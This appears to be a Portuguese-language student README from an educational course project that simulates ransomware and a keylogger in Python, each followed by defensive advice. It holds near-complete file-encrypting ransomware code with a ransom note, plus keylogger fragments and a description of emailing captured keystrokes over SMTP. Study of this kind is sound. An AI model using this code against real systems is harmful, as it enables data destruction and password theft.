# 🛡️ Simulação de Malware em Ambiente Controlado (Python)

## 📌 Sobre o Projeto

Este projeto foi desenvolvido como parte de um desafio prático da DIO com o objetivo de **compreender o funcionamento de malwares em um ambiente seguro e controlado**.

⚠️ **Aviso importante**:
Todo o código aqui apresentado deve ser utilizado **exclusivamente para fins educacionais**, em ambientes isolados (ex: máquinas virtuais), com arquivos de teste.

---

## 🎯 Objetivos

* Entender como funciona um ransomware (criptografia de arquivos)
* Compreender o conceito de keylogger (captura de entradas)
* Identificar vulnerabilidades exploradas por malwares
* Estudar práticas de defesa e prevenção

---

## 🔐 Parte 1: Ransomware Simulado

### 📖 Conceito

Ransomware é um tipo de malware que:

1. Criptografa arquivos da vítima
2. Impede o acesso aos dados
3. Exige pagamento para recuperação

---

## ⚙️ Estrutura do Código

### 1. `gerar_chave()`

```python
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
```

**Função:**

* Gera uma chave criptográfica usando `Fernet`
* Salva a chave em um arquivo (`chave.key`)

**Importância:**

* Essa chave é essencial para criptografar e descriptografar os arquivos

---

### 2. `carregar_chave()`

```python
def carregar_chave():
    return open("chave.key", "rb").read()
```

**Função:**

* Lê a chave previamente gerada

**Observação:**

* Em sistemas reais, a chave geralmente não fica acessível à vítima

---

### 3. `criptografar_arquivo(arquivo, chave)`

```python
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    
    with open(arquivo, "rb") as file:
        dados = file.read()
    
    dados_criptografados = f.encrypt(dados)
    
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)
```

**Função:**

* Lê o conteúdo de um arquivo
* Criptografa os dados
* Sobrescreve o arquivo com o conteúdo criptografado

---

### 4. `descriptografar_arquivo(arquivo, chave)`

```python
def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    
    with open(arquivo, "rb") as file:
        dados = file.read()
    
    dados_originais = f.decrypt(dados)
    
    with open(arquivo, "wb") as file:
        file.write(dados_originais)
```

**Função:**

* Reverte o processo de criptografia
* Recupera os dados originais

---

### 5. `encontrar_arquivos(diretorio)`

```python
def encontrar_arquivos(diretorio):
    lista = []
    
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    
    return lista
```

**Função:**

* Percorre diretórios
* Retorna lista de arquivos a serem processados

**Proteções básicas:**

* Evita criptografar o próprio script
* Evita criptografar a chave

---

### 6. `criar_mensagem_resgate()`

```python
def criar_mensagem_resgate():
    with open("LEIA_ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados\n")
        f.write("Este é um ambiente de simulação educacional\n")
```

**Função:**

* Cria uma mensagem simulando o comportamento de ransomware

---

### 7. `main()`

```python
def main():
    gerar_chave()
    chave = carregar_chave()
    
    arquivos = encontrar_arquivos("test_files")
    
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    
    criar_mensagem_resgate()
    
    print("Simulação concluída.")
```

**Fluxo:**

1. Gera chave
2. Carrega chave
3. Busca arquivos
4. Criptografa arquivos
5. Cria mensagem

---

## ⌨️ Parte 2: Keylogger Simulado (conceitual)

### 📖 Conceito

Keyloggers:

* Capturam entradas do teclado
* Armazenam ou enviam dados

### ⚠️ Observação

Nesta simulação, o foco é **educacional**, então:

* Pode-se registrar teclas localmente em arquivo `.txt`
* Não deve haver uso malicioso ou distribuição

---

## 🛡️ Parte 3: Defesa e Prevenção

### 🔐 Boas práticas

#### 1. Antivírus

* Detecta comportamentos suspeitos
* Bloqueia arquivos maliciosos

#### 2. Firewall

* Controla tráfego de rede
* Impede comunicação externa indevida

#### 3. Sandboxing

* Executa arquivos em ambiente isolado
* Evita impacto no sistema real

#### 4. Backup

* Mantém cópias seguras dos dados
* Principal defesa contra ransomware

#### 5. Conscientização do usuário

* Evitar abrir anexos desconhecidos
* Não clicar em links suspeitos

---


# 🔓 Módulo de Descriptografia (Ransomware Simulado)

## 📌 Visão Geral

Este módulo representa a etapa de **recuperação dos arquivos** previamente criptografados no ambiente de simulação.

Em um cenário real de ransomware, essa etapa só ocorre mediante pagamento.
Neste projeto, ela é implementada para fins **educacionais**, demonstrando como a criptografia pode ser revertida com a chave correta.


---

## 🔍 Explicação das Funções

### 🔑 `carregar_chave()`

```python
def carregar_chave():
    with open("chave.key", "rb") as file:
        return file.read()
```

**Função:**

* Lê a chave criptográfica armazenada no arquivo `chave.key`

**Importância:**

* Sem essa chave, não é possível reverter a criptografia

---

### 🔓 `descriptografar_arquivo(arquivo, chave)`

```python
def descriptografar_arquivo(arquivo, chave):
```

**Função:**

* Recebe um arquivo criptografado e a chave
* Restaura o conteúdo original

**Passo a passo:**

1. Cria um objeto `Fernet` com a chave
2. Lê os dados criptografados
3. Aplica `decrypt()`
4. Sobrescreve o arquivo com os dados originais

**Observação importante:**

* Se a chave estiver incorreta, ocorrerá erro na descriptografia

---

### 📁 `encontrar_arquivos(diretorio)`

```python
def encontrar_arquivos(diretorio):
```

**Função:**

* Percorre todos os arquivos dentro de um diretório

**Filtros aplicados:**

* Ignora:

  * O próprio script (`ransomware.py`)
  * Arquivos `.key` (para preservar a chave)

---

### 🚀 `main()`

```python
def main():
```

**Fluxo do programa:**

1. Carrega a chave
2. Localiza arquivos no diretório de teste
3. Aplica descriptografia em cada arquivo
4. Exibe mensagem final

---

## 🛡️ Reflexão de Segurança

Este módulo evidencia um ponto crítico:

👉 **Se a chave for recuperada, os dados podem ser restaurados.**
👉 **Se a chave for perdida, os dados se tornam inacessíveis.**

Por isso, boas práticas incluem:

* Backup de chaves
* Armazenamento seguro
* Controle de acesso


---
# ⌨️ Keylogger Simulado (Projeto Educacional)

## 📌 Visão Geral

Este módulo implementa um **keylogger simulado**, capaz de capturar entradas do teclado e armazená-las em um arquivo `.txt`.

---

## 🎯 Objetivo

* Entender como keyloggers capturam entradas do usuário
* Observar como dados podem ser armazenados localmente
* Compreender riscos relacionados à privacidade e segurança

---


---

## 🔍 Explicação do Código

### 📚 Biblioteca `pynput`

```python id="4x1kzq"
from pynput import keyboard
```

Permite capturar eventos do teclado em tempo real.

---

### 🚫 Conjunto `IGNORAR`

```python id="3b8n0s"
IGNORAR = {...}
```

**Função:**

* Define teclas que não serão registradas no log

**Motivo:**

* Evitar poluição do arquivo com teclas de controle irrelevantes

---

### ⌨️ Função `on_press(key)`

```python id="r7pzmt"
def on_press(key):
```

Essa função é chamada sempre que uma tecla é pressionada.

---

#### 🔤 Caso 1: Teclas comuns

```python id="zq2c1l"
f.write(key.char)
```

Captura:

* Letras (a, b, c...)
* Números (1, 2, 3...)
* Símbolos (@, #, etc.)

---

#### ⚠️ Caso 2: Teclas especiais

Quando `key.char` não existe, entra no `except`.

Tratamentos:

| Tecla     | Ação no arquivo   |
| --------- | ----------------- |
| Espaço    | `" "`             |
| Enter     | `\n` (nova linha) |
| Tab       | `\t`              |
| Backspace | `[BACKSPACE]`     |
| ESC       | `[ESC]`           |

Outras teclas:

```python
f.write(f"[{key}]")
```

---

### 🎧 Listener

```python id="mq8n2h"
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

**Função:**

* Fica escutando o teclado continuamente
* Executa `on_press()` a cada tecla pressionada

---

---

## 🛡️ Reflexão de Segurança

Este exemplo demonstra riscos reais:

### 🔓 Problemas explorados por keyloggers:

* Captura de senhas
* Roubo de informações pessoais
* Monitoramento invisível do usuário

---

## 🔐 Medidas de Defesa

### ✅ 1. Antivírus

* Detecta comportamento suspeito

### ✅ 2. Monitoramento de processos

* Identificar scripts rodando em segundo plano

### ✅ 3. Permissões do sistema

* Evitar execução de programas desconhecidos

### ✅ 4. Autenticação em dois fatores (2FA)

* Reduz impacto de vazamento de senha

### ✅ 5. Conscientização do usuário

* Não executar arquivos desconhecidos
* Evitar downloads suspeitos

---
# 📧 Envio Automático de Logs (Keylogger Simulado)

## 📌 Visão Geral

Este módulo simula a etapa de **exfiltração de dados**, onde as informações capturadas pelo keylogger são enviadas automaticamente por e-mail.


---

## 🎯 Objetivo

* Demonstrar como dados capturados podem ser enviados remotamente
* Entender o uso de SMTP em Python
* Simular comportamento real de malwares de forma segura

---


---

## 🔍 Explicação do Código

### 📚 Biblioteca `smtplib`

Permite enviar e-mails usando o protocolo SMTP.

---

### 📨 `MIMEText`

```python id="9pz2rm"
from email.mime.text import MIMEText
```

**Função:**

* Formata o conteúdo do e-mail corretamente

---

### ⏱️ `Timer`

```python id="2k8vqy"
from threading import Timer
```

**Função:**

* Executa uma função periodicamente (a cada 60 segundos)

---

## 🔄 Função `enviar_email()`

```python id="8x3klo"
def enviar_email():
```

**Fluxo:**

1. Verifica se há dados no `log`
2. Cria a mensagem
3. Conecta ao servidor SMTP
4. Envia o e-mail
5. Limpa o log
6. Agenda nova execução

---

## ⌨️ Função `on_press(key)`

```python id="l1r7dn"
def on_press(key):
```

**Função:**

* Captura teclas pressionadas
* Armazena no `log` (memória)

---

## 🔁 Integração

```python id="7czl4u"
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
```

* Inicia captura de teclado
* Dispara envio automático em paralelo

---

## 🔐 Importante sobre Gmail

O Gmail não permite login direto com senha comum.

👉 Use:

* **Senha de aplicativo (App Password)**
* Ou ambiente de teste/local

---

## 🛡️ Reflexão de Segurança

Este módulo demonstra um comportamento crítico:

👉 **Exfiltração de dados** — envio de informações sem conhecimento do usuário.

---

### 🚨 Riscos reais:

* Vazamento de senhas
* Roubo de dados pessoais
* Espionagem digital

---

## 🔐 Medidas de Defesa

### ✅ Monitoramento de rede

* Detectar tráfego suspeito

### ✅ Firewall

* Bloquear conexões não autorizadas

### ✅ Antivírus / EDR

* Detectar comportamento anômalo

### ✅ MFA (Autenticação multifator)

* Reduz impacto de vazamento

### ✅ Educação do usuário

* Evitar instalar softwares desconhecidos


---

## 📚 Aprendizados

* Envio de e-mails com Python
* Conceito de exfiltração de dados
* Integração entre captura e envio
* Importância da segurança em rede

---


## 🧪 Ambiente de Testes

Recomenda-se:

* Máquina virtual
* Execução local
* Uso apenas para testes controlados
---

## 🚀 Autor

Projeto desenvolvido para fins de estudo e portfólio.
